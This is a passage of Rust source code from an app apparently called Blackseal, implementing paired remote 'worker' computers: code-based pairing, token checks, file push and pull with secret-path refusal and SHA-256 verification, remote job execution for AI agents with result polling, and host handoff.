        let _ = writeln!(io::stderr(), "worker: {line}");
    }
}

fn install_worker_panic_hook(work_dir: PathBuf) {
    std::panic::set_hook(Box::new(move |info| {
        let location = info.location().map_or_else(
            || "unknown".to_owned(),
            |loc| format!("{}:{}:{}", loc.file(), loc.line(), loc.column()),
        );
        let payload = info
            .payload()
            .downcast_ref::<&str>()
            .copied()
            .or_else(|| info.payload().downcast_ref::<String>().map(String::as_str))
            .unwrap_or("non-string panic");
        let line = format!("PANIC at {location}: {payload}");
        append_worker_log(&work_dir, &line);
        let _ = writeln!(io::stderr(), "worker: {line}");
    }));
}

#[must_use]
pub fn start_worker(config: WorkerConfig) -> WorkerHandle {
    let stop = Arc::new(AtomicBool::new(false));
    let jobs = PeerJobs::default();
    let thread_stop = Arc::clone(&stop);
    let thread_jobs = jobs.clone();
    let handle = thread::spawn(move || {
        let Ok(addr) = normalize_addr(&config.addr) else {
            worker_note(&config.work_dir, config.headless, "invalid host address");
            return;
        };
        let home = std::env::var("HOME")
            .ok()
            .filter(|value| !value.is_empty())
            .or_else(|| std::env::var("USERPROFILE").ok().filter(|value| !value.is_empty()))
            .unwrap_or_default();
        let inherited: Env = std::env::vars_os().collect();
        let env = Arc::new(Environment::new(
            &config.data_dir,
            Path::new(&home),
            inherited,
        ));
        let snap = HostSnapshot {
            enabled: true,
            approval: "auto".into(),
            headless: config.headless,
            data_dir: config.data_dir.clone(),
            work_dir: config.work_dir.clone(),
            max_jobs: config.max_jobs.clamp(1, MAX_JOBS_CAP),
            env,
            jobs: thread_jobs,
        };
        let mut attempt = 0usize;
        let mut last_error = String::new();
        while !thread_stop.load(Ordering::Acquire) {
            let started = Instant::now();
            if let Err(error) = run_worker_session(&addr, &config, &snap, &thread_stop)
                && config.headless
                && error != last_error
            {
                worker_note(&config.work_dir, true, &error);
                last_error = error;
            }
            if thread_stop.load(Ordering::Acquire) {
                break;
            }
            if started.elapsed() >= Duration::from_secs(30) {
                attempt = 0;
                last_error.clear();
            }
            let delay_ms = WORKER_RETRY_MS
                .get(attempt)
                .copied()
                .unwrap_or(*WORKER_RETRY_MS.last().unwrap_or(&4_000));
            attempt = (attempt + 1).min(WORKER_RETRY_MS.len().saturating_sub(1));
            if worker_sleep(&thread_stop, Duration::from_millis(delay_ms)) {
                break;
            }
        }
    });
    WorkerHandle {
        stop,
        jobs,
        thread: Some(handle),
    }
}

pub fn pair_cli(addr: &str, code: &str, token_file: &Path) -> std::process::ExitCode {
    let normalized = match normalize_addr(addr) {
        Ok(value) => value,
        Err(error) => {
            eprintln!("{error}");
            return std::process::ExitCode::from(2);
        }
    };
    if !is_pair_code(code) {
        eprintln!("Enter the 6-digit pairing code shown on the host computer.");
        return std::process::ExitCode::from(2);
    }
    let token = match redeem_pair_code(&normalized, code) {
        Ok(value) => value,
        Err(error) => {
            eprintln!("{error}");
            return std::process::ExitCode::from(1);
        }
    };
    if let Some(parent) = token_file
        .parent()
        .filter(|parent| !parent.as_os_str().is_empty())
        && let Err(error) = create_dir(parent)
    {
        eprintln!("Could not create token folder {}: {error}", parent.display());
        return std::process::ExitCode::from(1);
    }
    if let Err(error) = write_atomic(token_file, &token) {
        eprintln!("Could not write worker token to {}: {error}", token_file.display());
        return std::process::ExitCode::from(1);
    }
    println!("Paired with {normalized}. Saved worker token to {}.", token_file.display());
    std::process::ExitCode::SUCCESS
}

pub fn run_cli(addr: &str, token_file: &Path, work_dir: Option<&Path>) -> std::process::ExitCode {
    let home = std::env::var("HOME")
        .ok()
        .filter(|value| !value.is_empty())
        .or_else(|| {
            std::env::var("USERPROFILE")
                .ok()
                .filter(|value| !value.is_empty())
        })
        .unwrap_or_default();
    let chosen_work = match work_dir {
        Some(dir) => dir.to_path_buf(),
        None if !home.is_empty() => PathBuf::from(&home).join(DEFAULT_WORK_FOLDER),
        None => {
            let _ = writeln!(io::stderr(), "Specify a work directory when HOME/USERPROFILE is unset.");
            return std::process::ExitCode::from(2);
        }
    };
    install_worker_panic_hook(chosen_work.clone());
    worker_note(
        &chosen_work,
        true,
        &format!(
            "starting (user={}, addr={addr}, token_file={}, work_dir={})",
            current_os_user(),
            token_file.display(),
            chosen_work.display()
        ),
    );
    let Ok(raw_token) = fs::read_to_string(token_file) else {
        worker_note(
            &chosen_work,
            true,
            &format!("could not read worker token file: {}", token_file.display()),
        );
        return std::process::ExitCode::from(1);
    };
    let token = trim(&raw_token).to_owned();
    if !token.starts_with("bsr_") || token.len() < 20 {
        worker_note(
            &chosen_work,
            true,
            &format!("invalid worker token in {}", token_file.display()),
        );
        return std::process::ExitCode::from(1);
    }
    let normalized = match normalize_addr(addr) {
        Ok(value) => value,
        Err(error) => {
            worker_note(&chosen_work, true, &error);
            return std::process::ExitCode::from(2);
        }
    };
    let data_dir = token_file
        .parent()
        .filter(|parent| !parent.as_os_str().is_empty())
        .map_or_else(|| chosen_work.clone(), Path::to_path_buf);
    let id = worker_id(&data_dir);
    let handle = start_worker(WorkerConfig {
        addr: normalized,
        token,
        data_dir,
        work_dir: chosen_work,
        max_jobs: DEFAULT_MAX_JOBS,
        id,
        name: String::new(),
        headless: true,
    });
    let stopping = Arc::clone(&handle.stop);
    #[cfg(unix)]
    if let Ok(mut signals) =
        signal_hook::iterator::Signals::new([signal_hook::consts::SIGTERM, signal_hook::consts::SIGINT])
    {
        thread::spawn(move || {
            if (&mut signals).into_iter().next().is_some() {
                stopping.store(true, Ordering::Release);
            }
        });
    }
    #[cfg(windows)]
    let _ = ctrlc::set_handler(move || {
        stopping.store(true, Ordering::Release);
    });
    while !handle.stop.load(Ordering::Acquire) {
        thread::sleep(Duration::from_millis(500));
    }
    handle.stop();
    std::process::ExitCode::SUCCESS
}

fn connect_peer(addr: &str) -> Result<TcpStream, String> {
    let normalized = normalize_addr(addr)?;
    let addrs: Vec<_> = normalized
        .to_socket_addrs()
        .map_err(|error| format!("Could not resolve {normalized}: {error}"))?
        .collect();
    if addrs.is_empty() {
        return Err(format!("No address found for {normalized}."));
    }
    let mut last_error = String::new();
    for sock in addrs {
        match TcpStream::connect_timeout(&sock, CONNECT_TIMEOUT) {
            Ok(stream) => {
                stream.set_nonblocking(false).ok();
                stream.set_nodelay(true).ok();
                stream.set_read_timeout(Some(RPC_TIMEOUT)).ok();
                stream.set_write_timeout(Some(RPC_TIMEOUT)).ok();
                return Ok(stream);
            }
            Err(error) => {
                last_error = error.to_string();
            }
        }
    }
    Err(format!("Could not reach {normalized}: {last_error}"))
}

#[must_use]
pub fn is_pair_code(raw: &str) -> bool {
    remote::clean_pair_code(raw).is_some()
}

pub fn redeem_pair_code(addr: &str, code: &str) -> Result<String, String> {
    let Some(digits) = remote::clean_pair_code(code) else {
        return Err("Enter a valid 6-digit pairing code.".into());
    };
    let mut stream = connect_peer(addr)?;
    stream.set_read_timeout(Some(CONNECT_TIMEOUT)).ok();
    stream.set_write_timeout(Some(CONNECT_TIMEOUT)).ok();
    if !send(&mut stream, &json!({ "pair": { "code": digits } })) {
        return Err("Connection closed while sending pairing code.".into());
    }
    let mut reader = FrameReader::new();
    let reply = reader.next(&mut stream)?;
    stream.shutdown(Shutdown::Both).ok();
    if reply.get("ok") == Some(&Value::Bool(true)) {
        let token = text(&reply, "token").to_owned();
        if !token.starts_with("bsr_") || token.len() < 20 {
            return Err("Host returned an invalid connection token.".into());
        }
        Ok(token)
    } else {
        Err(text(&reply, "error").to_owned())
    }
}

pub(super) fn peer_rpc(
    target: &PeerTarget,
    op: &str,
    mut body: Value,
    timeout: Duration,
) -> Result<Value, String> {
    let mut stream = target.connect(timeout.min(CONNECT_TIMEOUT))?;
    stream.set_read_timeout(Some(timeout)).ok();
    stream.set_write_timeout(Some(timeout)).ok();
    if let Some(map) = body.as_object_mut() {
        let tok = target.token();
        if !tok.is_empty() {
            map.insert("token".into(), tok.into());
        }
        map.insert("op".into(), op.into());
    }
    if !send(&mut stream, &json!({ "peer": body })) {
        return Err("Connection closed while sending request.".into());
    }
    let mut reader = FrameReader::new();
    let reply = reader.next(&mut stream)?;
    stream.shutdown(Shutdown::Both).ok();
    if reply.get("ok") == Some(&Value::Bool(true)) {
        Ok(reply.get("result").cloned().unwrap_or(Value::Null))
    } else {
        Err(text(&reply, "error").to_owned())
    }
}

pub(super) fn peer_put_file(
    target: &PeerTarget,
    local: &Path,
    remote_rel: &str,
    home: &str,
    secret_folders: &[&str],
) -> Result<Value, String> {
    let canon = fs::canonicalize(local).map_err(|error| format!("Local file error: {error}"))?;
    if files::is_secret(&canon.to_string_lossy(), home, secret_folders) {
        return Err(format!("Refused to send secret file: {}", canon.display()));
    }
    let meta_size = fs::metadata(&canon).map_err(|error| error.to_string())?.len();
    if meta_size > MAX_TRANSFER_BYTES {
        return Err(format!(
            "File exceeds the {} MB peer transfer limit.",
            MAX_TRANSFER_BYTES / (1024 * 1024)
        ));
    }
    let (size, sha) = sha256_file(&canon).map_err(|error| error.to_string())?;
    if size > MAX_TRANSFER_BYTES {
        return Err(format!(
            "File exceeds the {} MB peer transfer limit.",
            MAX_TRANSFER_BYTES / (1024 * 1024)
        ));
    }
    let mut stream = target.connect(CONNECT_TIMEOUT)?;
    if !send(
        &mut stream,
        &json!({
            "peer": {
                "token": target.token(),
                "op": "put",
                "path": remote_rel,
                "size": size,
                "sha256": sha,
            }
        }),
    ) {
        return Err("Connection closed while starting upload.".into());
    }
    let mut reader = FrameReader::new();
    let ready = reader.next(&mut stream)?;
    if ready.get("ok") != Some(&Value::Bool(true)) {
        return Err(text(&ready, "error").to_owned());
    }
    let mut file = File::open(&canon).map_err(|error| error.to_string())?;
    let mut buf = vec![0u8; CHUNK_BYTES];
    loop {
        let count = file.read(&mut buf).map_err(|error| error.to_string())?;
        if count == 0 {
            break;
        }
        let encoded = STANDARD.encode(buf.get(..count).unwrap_or_default());
        if !send(&mut stream, &json!({ "chunk": encoded })) {
            return Err("Connection closed during upload.".into());
        }
    }
    let done = reader.next(&mut stream)?;
    stream.shutdown(Shutdown::Both).ok();
    if done.get("ok") == Some(&Value::Bool(true)) {
        Ok(done)
    } else {
        Err(text(&done, "error").to_owned())
    }
}

fn push_dir(
    target: &PeerTarget,
    local_dir: &Path,
    remote_base: &str,
    home: &str,
    secret_folders: &[&str],
) -> Result<Value, String> {
    let root = fs::canonicalize(local_dir).map_err(|error| error.to_string())?;
    let mut stack = vec![root.clone()];
    let mut count = 0usize;
    let mut total_bytes = 0u64;
    let mut skipped_secrets = Vec::new();
    let base_clean = valid_rel_path(remote_base)?;
    while let Some(dir) = stack.pop() {
        let entries = fs::read_dir(&dir).map_err(|error| error.to_string())?;
        for entry in entries.flatten() {
            let path = entry.path();
            let name = entry.file_name().to_string_lossy().into_owned();
            if name == ".git"
                || name == "node_modules"
                || name == ".DS_Store"
                || name.starts_with(".bs-tmp-")
                || name.starts_with(".bs-get-")
            {
                continue;
            }
            let Ok(meta) = fs::symlink_metadata(&path) else {
                continue;
            };
            if meta.file_type().is_symlink() {
                continue;
            }
            if meta.is_dir() {
                stack.push(path);
                continue;
            }
            if !meta.is_file() {
                continue;
            }
            if count >= MAX_DIR_FILES {
                return Err(format!("Directory exceeds {MAX_DIR_FILES} files; send a zip archive instead."));
            }
            let rel = path
                .strip_prefix(&root)
                .map_err(|error| error.to_string())?;
            if files::is_secret(&path.to_string_lossy(), home, secret_folders) {
                skipped_secrets.push(rel.to_string_lossy().replace('\\', "/"));
                continue;
            }
            let remote_path = base_clean
                .join(rel)
                .to_string_lossy()
                .replace('\\', "/");
            let uploaded = peer_put_file(target, &path, &remote_path, home, secret_folders)?;
            count += 1;
            total_bytes = total_bytes.saturating_add(uploaded.get("bytes").and_then(Value::as_u64).unwrap_or(0));
        }
    }
    Ok(json!({
        "ok": true,
        "files": count,
        "bytes": total_bytes,
        "skippedSecrets": skipped_secrets,
        "path": base_clean.to_string_lossy().replace('\\', "/"),
    }))
}

pub(super) fn peer_get_file(
    target: &PeerTarget,
    remote_rel: &str,
    local_dest: &Path,
    home: &str,
    secret_folders: &[&str],
) -> Result<Value, String> {
    if local_dest.is_dir() {
        return Err("Destination is a directory; provide a file path.".into());
    }
    if let Some(parent) = local_dest.parent()
        && !parent.as_os_str().is_empty()
    {
        create_dir(parent).map_err(|error| error.to_string())?;
    }
    let parent = local_dest.parent().unwrap_or_else(|| Path::new("."));
    let canon_parent = fs::canonicalize(parent).unwrap_or_else(|_| parent.to_path_buf());
    let file_name = local_dest
        .file_name()
        .ok_or_else(|| "Destination must be a file path.".to_owned())?;
    let checked_dest = canon_parent.join(file_name);
    if files::is_secret(&checked_dest.to_string_lossy(), home, secret_folders) {
        return Err(format!("Refused to overwrite secret path: {}", checked_dest.display()));
    }
    let mut stream = target.connect(CONNECT_TIMEOUT)?;
    send(
        &mut stream,
        &json!({
            "peer": {
                "token": target.token(),
                "op": "get",
                "path": remote_rel,
            }
        }),
    );
    let mut reader = FrameReader::new();
    let head = reader.next(&mut stream)?;
    if head.get("ok") != Some(&Value::Bool(true)) {
        return Err(text(&head, "error").to_owned());
    }
    let size = head.get("size").and_then(Value::as_u64).unwrap_or(0);
    let expected_sha = text(&head, "sha256").to_ascii_lowercase();
    let temp = canon_parent.join(format!(".bs-get-{}-{}", std::process::id(), &uuid()[..8]));
    let mut out = File::create(&temp).map_err(|error| error.to_string())?;
    let mut hasher = Sha256::new();
    let mut got = 0u64;
    let res = (|| -> Result<String, String> {
        while got < size {
            let msg = reader.next(&mut stream)?;
            let encoded = text(&msg, "chunk");
            if encoded.is_empty() {
                return Err(text(&msg, "error").to_owned());
            }
            let bytes = STANDARD
                .decode(encoded)
                .map_err(|error| format!("Invalid base64 chunk: {error}"))?;
            got = got.saturating_add(u64::try_from(bytes.len()).unwrap_or(u64::MAX));
            if got > size {
                return Err("Received more bytes than declared.".into());
            }
            hasher.update(&bytes);
            out.write_all(&bytes).map_err(|error| error.to_string())?;
        }
        out.flush().map_err(|error| error.to_string())?;
        drop(out);
        let done = reader.next(&mut stream)?;
        if done.get("ok") != Some(&Value::Bool(true)) {
            return Err("Transfer did not complete cleanly.".into());
        }
        let actual_sha = hex_digest(&hasher.finalize());
        if !expected_sha.is_empty() && actual_sha != expected_sha {
            return Err("Downloaded file failed SHA-256 integrity check.".into());
        }
        fs::rename(&temp, local_dest).map_err(|error| error.to_string())?;
        Ok(actual_sha)
    })();
    stream.shutdown(Shutdown::Both).ok();
    match res {
        Ok(sha) => Ok(json!({
            "ok": true,
            "localPath": local_dest.to_string_lossy(),
            "remotePath": remote_rel,
            "bytes": got,
            "sha256": sha,
        })),
        Err(error) => {
            fs::remove_file(&temp).ok();
            Err(error)
        }
    }
}

fn format_job_result(peer_name: &str, result: &Value) -> String {
    let id = text(result, "id");
    let state = text(result, "state");
    let code = result.get("exitCode").and_then(Value::as_i64);
    let duration_ms = result.get("durationMs").and_then(Value::as_u64).unwrap_or(0);
    let stdout = trim(text(result, "stdout"));
    let stderr = trim(text(result, "stderr"));
    let mut lines = vec![format!(
        "Remote job {id} on {peer_name} finished: {state}{} ({}.{}s).",
        code.map_or_else(String::new, |c| format!(" (exit {c})")),
        duration_ms / 1000,
        (duration_ms % 1000) / 100
    )];
    let cmd = text(result, "command");
    if !cmd.is_empty() {
        lines.push(format!("Command: {cmd}"));
    }
    if !stdout.is_empty() {
        lines.push(format!("stdout:\n{}", cut(stdout, 4_000)));
    }
    if !stderr.is_empty() {
        lines.push(format!("stderr:\n{}", cut(stderr, 2_000)));
    }
    lines.join("\n\n")
}

fn spawn_job_watcher(
    inbox: Sender<Step>,
    peer: PeerTarget,
    job_id: String,
    agent_id: String,
    origin_chat: Option<String>,
    label: String,
) {
    let peer_name = peer.name().to_owned();
    thread::spawn(move || {
        let mut delay = WATCH_MIN_POLL;
        let mut failures = 0u32;
        let final_body = loop {
            thread::sleep(delay);
            delay = (delay + Duration::from_secs(1)).min(WATCH_MAX_POLL);
            match peer_rpc(&peer, "status", json!({ "jobId": job_id }), RPC_TIMEOUT) {
                Ok(result) => {
                    failures = 0;
                    if text(&result, "state") != "running" {
                        break format_job_result(&peer_name, &result);
                    }
                }
                Err(error) => {
                    failures += 1;
                    if failures >= MAX_WATCH_RETRIES {
                        break format!(
                            "Lost contact with {peer_name} while watching job {job_id}: {error}. Check status with computer action=\"status\"."
                        );
                    }
                }
            }
        };
        inbox
            .send(Box::new(move |desk| {
                let Some(pane) = desk.found(&agent_id) else {
                    return;
                };
                let to_name = text(pane, "name").to_owned();
                let mut letter = json!({
                    "id": uuid(),
                    "kind": "result",
                    "from": format!("Computer ({peer_name})"),
                    "fromId": "",
                    "to": to_name,
                    "toName": to_name,
                    "toId": agent_id,
                    "auto": true,
                    "title": format!("{peer_name}: {label}"),
                    "body": final_body,
                    "at": desk.now,
                    "read": false,
                    "files": [],
                });
                if let Some(chat) = origin_chat
                    && let Some(map) = letter.as_object_mut()
                {
                    map.insert("chat".into(), chat.into());
                }
                desk.store.mail.insert(0, letter.clone());
                let _ = desk.wake(&letter);
                desk.save();
                desk.sync();
            }))
            .ok();
    });
}

pub(super) fn find_target(data: &Path, workers: &WorkerHub, wanted: &str) -> Result<PeerTarget, String> {
    let mut targets: Vec<PeerTarget> = workers
        .list_targets()
        .into_iter()
        .map(|(target, _)| target)
        .collect();
    for peer in load_peers(data) {
        let shadowed = targets.iter().any(|existing| {
            existing.id() == peer.id || existing.name().eq_ignore_ascii_case(&peer.name)
        });
        if !shadowed {
            targets.push(PeerTarget::Direct(peer));
        }
    }
    if targets.is_empty() {
        return Err(
            "No connected computers yet. Open Blackseal on your other computer and connect it via View Another Computer, or pair one in Settings → General → Other Computers.".into(),
        );
    }
    let query = trim(wanted);
    if query.is_empty() {
        if let Some(only) = targets.first().filter(|_| targets.len() == 1) {
            return Ok(only.clone());
        }
        let names: Vec<&str> = targets.iter().map(PeerTarget::name).collect();
        return Err(format!(
            "Specify which computer to use (peer): {}.",
            names.join(", ")
        ));
    }
    targets
        .into_iter()
        .find(|peer| peer.id() == query || peer.name().eq_ignore_ascii_case(query))
        .ok_or_else(|| format!("No connected computer named \"{query}\". Call computer list first."))
}

fn run_remote_job(
    peer: &PeerTarget,
    inbox: Sender<Step>,
    my_name: &str,
    agent_id: String,
    origin_chat: Option<String>,
    agent_name: &str,
    args: &Value,
) -> Outcome {
    let background = args.get("background") == Some(&Value::Bool(true));
    let wait_secs = if background {
        0
    } else {
        args.get("wait_seconds")
            .and_then(Value::as_u64)
            .unwrap_or(DEFAULT_WAIT_SECS)
            .min(MAX_WAIT_SECS)
    };
    let raw_label = trim(text(args, "label"));
    let prog = trim(text(args, "program"));
    let label = if !raw_label.is_empty() {
        raw_label.to_owned()
    } else if prog.is_empty() {
        cut(trim(text(args, "command")), 48).to_owned()
    } else {
        prog.to_owned()
    };
    let payload = json!({
        "program": text(args, "program"),
        "args": args.get("args").cloned().unwrap_or_else(|| json!([])),
        "command": text(args, "command"),
        "cwd": text(args, "cwd"),
        "timeout": args.get("timeout").cloned().unwrap_or_else(|| json!(DEFAULT_JOB_TIMEOUT)),
        "label": label,
        "fromPeer": my_name,
        "agent": agent_name,
    });
    let call_started = Instant::now();
    let started = peer_rpc(peer, "run", payload, RUN_RPC_TIMEOUT)?;
    let job_id = text(&started, "id").to_owned();
    let total_deadline = call_started + TOTAL_WAIT_BUDGET;
    let wait_deadline = (Instant::now() + Duration::from_secs(wait_secs)).min(total_deadline);
    if wait_secs > 0 {
        let mut poll = Duration::from_millis(500);
        while Instant::now() < wait_deadline {
            thread::sleep(poll);
            poll = (poll + Duration::from_millis(500)).min(Duration::from_secs(2));
            let poll_timeout = total_deadline
                .saturating_duration_since(Instant::now())
                .clamp(Duration::from_secs(1), RPC_TIMEOUT);
            if let Ok(status) = peer_rpc(peer, "status", json!({ "jobId": job_id }), poll_timeout)
                && text(&status, "state") != "running"
            {
                return Ok(status);
            }
        }
    }
    spawn_job_watcher(inbox, peer.clone(), job_id.clone(), agent_id, origin_chat, label);
    Ok(json!({
        "id": job_id,
        "peer": peer.name(),
        "state": "running",
        "autoWake": true,
        "message": format!(
            "Running on {}. You will be woken automatically with the result when it finishes — end your turn if you have nothing else to do.",
            peer.name()
        ),
    }))
}

struct DispatchContext<'a> {
    home: &'a str,
    data_dir: &'a str,
    cwd: &'a str,
    my_name: &'a str,
    agent_name: &'a str,
    origin_chat: Option<String>,
    inbox: Sender<Step>,
}

fn dispatch_computer_action(
    peer: &PeerTarget,
    action: &str,
    args: &Value,
    agent_id: String,
    ctx: DispatchContext<'_>,
) -> Outcome {
    let secret_folders = [ctx.data_dir];
    match action {
        "info" => peer_rpc(peer, "info", json!({}), CONNECT_TIMEOUT).map_err(Fault::from),
        "ls" => peer_rpc(peer, "ls", json!({ "path": text(args, "path") }), RPC_TIMEOUT).map_err(Fault::from),
        "mkdir" => peer_rpc(peer, "mkdir", json!({ "path": text(args, "path") }), RPC_TIMEOUT).map_err(Fault::from),
        "rm" => peer_rpc(peer, "rm", json!({ "path": text(args, "path") }), RPC_TIMEOUT).map_err(Fault::from),
        "jobs" => peer_rpc(peer, "jobs", json!({}), RPC_TIMEOUT).map_err(Fault::from),
        "status" => peer_rpc(peer, "status", json!({ "jobId": text(args, "job_id") }), RPC_TIMEOUT).map_err(Fault::from),
        "cancel" => peer_rpc(peer, "cancel", json!({ "jobId": text(args, "job_id") }), RPC_TIMEOUT).map_err(Fault::from),
        "push" => {
            let from = text(args, "from");
            let to = text(args, "to");
            if from.is_empty() || to.is_empty() {
                return fail("Provide both 'from' (local path) and 'to' (remote relative path).");
            }
            let local = resolve_local_path(from, ctx.cwd)?;
            if !local.exists() {
                return fail(format!("Local path does not exist: {}", local.display()));
            }
            if local.is_dir() {
                push_dir(peer, &local, to, ctx.home, &secret_folders).map_err(Fault::from)
            } else {
                peer_put_file(peer, &local, to, ctx.home, &secret_folders).map_err(Fault::from)
            }
        }
        "pull" => {
            let from = text(args, "from");
            let to = text(args, "to");
            if from.is_empty() || to.is_empty() {
                return fail("Provide both 'from' (remote relative path) and 'to' (local path).");
            }
            let local = resolve_local_path(to, ctx.cwd)?;
            peer_get_file(peer, from, &local, ctx.home, &secret_folders).map_err(Fault::from)
        }
        "run" => run_remote_job(
            peer,
            ctx.inbox,
            ctx.my_name,
            agent_id,
            ctx.origin_chat,
            ctx.agent_name,
            args,
        ),
        other => fail(format!("Unknown computer action: {other}")),
    }
}

fn run_switch_host(
    target: &PeerTarget,
    data_dir: &Path,
    temp_bundle: &Path,
    home: &str,
    data_str: &str,
    running: &[String],
) -> Result<Value, Fault> {
    let peer_name = target.name();
    let peer_addr = target.addr();
    if let Err(error) = super::handoff::pack_workspace(data_dir, temp_bundle) {
        fs::remove_file(temp_bundle).ok();
        return Err(error.into());
    }
    let secret_folders = [data_str];
    let up = peer_put_file(
        target,
        temp_bundle,
        ".bs-handoff/bundle.bsw",
        home,
        &secret_folders,
    );
    fs::remove_file(temp_bundle).ok();
    up?;
    let applied = match peer_rpc(
        target,
        "applyHostState",
        json!({ "path": ".bs-handoff/bundle.bsw" }),
        Duration::from_secs(120),
    ) {
        Ok(value) => value,
        Err(error) => {
            let _ = peer_rpc(
                target,
                "rm",
                json!({ "path": ".bs-handoff/bundle.bsw" }),
                Duration::from_secs(10),
            );
            return Err(error.into());
        }
    };
    let port = applied
        .get("port")
        .and_then(Value::as_u64)
        .and_then(|value| u16::try_from(value).ok())
        .unwrap_or(DEFAULT_PORT);
    let host_only = host_part(peer_addr);
    let connect_addr = if peer_addr.contains(':')
        && !peer_addr.starts_with('[')
        && peer_addr.chars().filter(|&c| c == ':').count() == 1
    {
        peer_addr.to_owned()
    } else {
        normalize_addr(&format!(
            "{}:{}",
            if host_only.contains(':') {
                format!("[{host_only}]")
            } else {
                host_only.to_owned()
            },
            port
        ))
        .unwrap_or_else(|_| peer_addr.to_owned())
    };
    Ok(json!({
        "switched": true,
        "interrupted": running,
        "files": applied.get("files").cloned().unwrap_or(Value::Null),
        "bytes": applied.get("bytes").cloned().unwrap_or(Value::Null),
        "remoteEnabledChanged": applied.get("remoteEnabledChanged") == Some(&Value::Bool(true)),
        "remoteHost": text(&applied, "remoteHost"),
        "remotePort": port,
        "newHost": {
            "name": fallback_text(text(&applied, "name"), peer_name),
            "addr": connect_addr,
            "token": text(&applied, "token"),
        }
    }))
}

impl Desk {
    pub(super) fn peer_work_dir(&self) -> PathBuf {
        let saved = self.setting("peerWorkDir");
        if !saved.is_empty() {
            return PathBuf::from(saved);
        }
        self.data.join(DEFAULT_WORK_FOLDER)
    }

    pub(super) fn peer_approval(&self) -> &'static str {
        if self.setting("peerApproval") == "auto" {
            "auto"
        } else {
            "ask"
        }
    }

    pub(super) fn peer_max_jobs(&self) -> usize {
        self.store
            .state
            .get("peerMaxJobs")
            .and_then(Value::as_u64)
            .and_then(|value| usize::try_from(value).ok())
            .unwrap_or(DEFAULT_MAX_JOBS)
            .clamp(1, MAX_JOBS_CAP)
    }

    pub(super) fn peer_settings_json(&self) -> Value {
        let mut peers = self.workers.list_public();
        for peer in load_peers(&self.data) {
            let shadowed = peers.iter().any(|existing| {
                text(existing, "id") == peer.id
                    || text(existing, "name").eq_ignore_ascii_case(&peer.name)
            });
            if !shadowed {
                peers.push(peer.public());
            }
        }
        json!({
            "execEnabled": self.on("peerExecEnabled"),
            "approval": self.peer_approval(),
            "workDir": self.peer_work_dir().to_string_lossy(),
            "maxJobs": self.peer_max_jobs(),
            "activeJobs": self.peers.active_count(),
            "computerName": computer_name(),
            "gpu": detect_gpu(),
            "os": std::env::consts::OS,
            "peers": peers,
        })
    }

    pub(super) fn mobile_computers(&self) -> Vec<Value> {
        let host_gpu = detect_gpu();
        let mut rows = vec![json!({
            "id": "host",
            "name": computer_name(),
            "os": std::env::consts::OS,
            "gpu": host_gpu,
            "online": true,
            "host": true,
            "activeJobs": self.peers.active_count(),
            "maxJobs": self.peer_max_jobs(),
        })];
        let mut preferred_idx = 0usize;
        for (target, info) in self.workers.list_targets() {
            let gpu = text(&info, "gpu").to_owned();
            let gpu_lower = gpu.to_ascii_lowercase();
            let discrete = ["nvidia", "geforce", "rtx", "gtx", "radeon", "amd"]
                .iter()
                .any(|tag| gpu_lower.contains(tag));
            let active_jobs = info.get("activeJobs").and_then(Value::as_u64).unwrap_or(0);
            let max_jobs = info.get("maxJobs").and_then(Value::as_u64).unwrap_or(0);
            let idx = rows.len();
            rows.push(json!({
                "id": target.id(),
                "name": target.name(),
                "os": text(&info, "os"),
                "gpu": gpu,
                "online": true,
                "host": false,
                "mode": "worker",
                "activeJobs": active_jobs,
                "maxJobs": max_jobs,
            }));
            if discrete && preferred_idx == 0 {
                preferred_idx = idx;
            }
        }
        for peer in load_peers(&self.data) {
            let shadowed = rows.iter().any(|existing| {
                text(existing, "id") == peer.id
                    || text(existing, "name").eq_ignore_ascii_case(&peer.name)
            });
            if !shadowed {
                rows.push(json!({
                    "id": peer.id,
                    "name": peer.name,
                    "os": "",
                    "gpu": "",
                    "online": Value::Null,
                    "host": false,
                    "mode": "peer",
                }));
            }
        }
        if let Some(map) = rows.get_mut(preferred_idx).and_then(Value::as_object_mut) {
            map.insert("preferred".into(), Value::Bool(true));
        }
        rows
    }

    pub(super) fn set_peer_work_dir(&mut self, raw: &str) -> Outcome<()> {
        let trimmed = trim(raw);
        if trimmed.is_empty() {
            self.store.state.shift_remove("peerWorkDir");
            return Ok(());
        }
        if access::is_broad_path(trimmed) {
            return fail("Choose a dedicated subfolder instead of your home, drive, or system folder.");
        }
        let path = Path::new(trimmed);
        if !path.is_absolute() || has_traversal(path) {
            return fail("Choose an absolute folder path.");
        }
        let canon = ensure_root(path)?;
        self.store
            .state
            .insert("peerWorkDir".into(), canon.to_string_lossy().into_owned().into());
        Ok(())
    }

    pub(super) fn add_peer(&mut self, args: &Value, answer: Answer) {
        let name = trim(text(args, "name")).to_owned();
        let raw_addr = text(args, "addr").to_owned();
        let raw_token = trim(text(args, "token")).to_owned();
        if name.len() > MAX_NAME_LEN {
            return answer(self, fail("Computer name must be 80 characters or fewer."));
        }
        let use_code = is_pair_code(&raw_token);
        if !use_code && (!raw_token.starts_with("bsr_") || raw_token.len() < 20) {
            return answer(
                self,
                fail("Enter the 6-digit pairing code or a valid bsr_ connection token."),
            );
        }
        let addr = match normalize_addr(&raw_addr) {
            Ok(addr) => addr,
            Err(error) => return answer(self, fail(error)),
        };
        let data = self.data.clone();
        self.work(
            move || {
                let token = if use_code {
                    redeem_pair_code(&addr, &raw_token)?
                } else {
                    raw_token
                };
                let candidate = SavedPeer {
                    id: uuid()[..8].to_owned(),
                    name,
                    addr,
                    token,
                };
                let target = PeerTarget::Direct(candidate.clone());
                let info = peer_rpc(&target, "info", json!({}), CONNECT_TIMEOUT)?;
                let mut saved = candidate;
                if saved.name.is_empty() {
                    let remote_name = trim(text(&info, "name"));
                    cut(
                        if remote_name.is_empty() { "Computer" } else { remote_name },
                        MAX_NAME_LEN,
                    )
                    .clone_into(&mut saved.name);
                }
                Ok::<(SavedPeer, Value), Fault>((saved, info))
            },
            move |desk, outcome| match outcome {
                Ok((saved, info)) => {
                    let public = saved.public();
                    let saved_res = update_peers(&data, |peers| {
                        peers.retain(|peer| !peer.name.eq_ignore_ascii_case(&saved.name));
                        peers.push(saved);
                        Ok(())
                    });
                    if let Err(error) = saved_res {
                        return answer(desk, fail(error));
                    }
                    desk.sync();
                    answer(desk, Ok(json!({ "peer": public, "info": info })));
                }
                Err(error) => answer(desk, Err(error)),
            },
        );
    }

    pub(super) fn remove_peer(&mut self, id: &str) -> Outcome {
        let disconnected = self.workers.disconnect_one(id);
        let mut removed_saved = false;
        let res = update_peers(&self.data, |peers| {
            let before = peers.len();
